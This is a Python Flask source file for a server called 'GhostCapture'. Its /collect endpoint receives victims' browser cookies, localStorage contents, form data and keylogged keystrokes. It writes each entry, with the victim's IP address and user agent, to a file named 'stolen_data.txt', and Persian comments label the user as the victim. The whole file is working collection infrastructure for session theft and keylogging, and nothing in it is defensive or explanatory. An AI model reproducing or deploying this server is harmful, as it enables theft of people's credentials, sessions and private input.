import os
from datetime import datetime
from flask import Flask, request, jsonify

app = Flask(__name__)

@app.route('/')
def home():
    return "GhostCapture Server is running!", 200

@app.route('/health', methods=['GET', 'HEAD'])
def health():
    return "OK", 200

@app.route('/collect', methods=['POST'])
def collect():
    try:
        data = request.get_json()
        if not data:
            return jsonify({"status": "error"}), 400

        # گرفتن IP کاربر (قربانی)
        user_ip = request.remote_addr
        user_agent = request.headers.get('User-Agent', 'Unknown')

        # ذخیره در فایل متنی
        with open("stolen_data.txt", "a", encoding="utf-8") as f:
            f.write(f"\n{'='*50}\n")
            f.write(f"[*] Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"[*] IP: {user_ip}\n")
            f.write(f"[*] User-Agent: {user_agent}\n")
            f.write(f"[*] Type: {data.get('type', 'unknown')}\n")
            f.write(f"[*] Data:\n")
            
            if data.get('type') == 'cookies':
                f.write(data.get('data', '') + "\n")
            elif data.get('type') == 'form_data':
                f.write(f"URL: {data.get('url')}\n")
                f.write(f"LocalStorage: {data.get('localStorage')}\n")
                f.write(f"Forms: {data.get('forms')}\n")
            elif data.get('type') == 'keylog':
                f.write(f"URL: {data.get('url')}\n")
                f.write(f"Keys: {data.get('data')}\n")
            
            f.write(f"{'='*50}\n")

        return jsonify({"status": "success"}), 200

    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)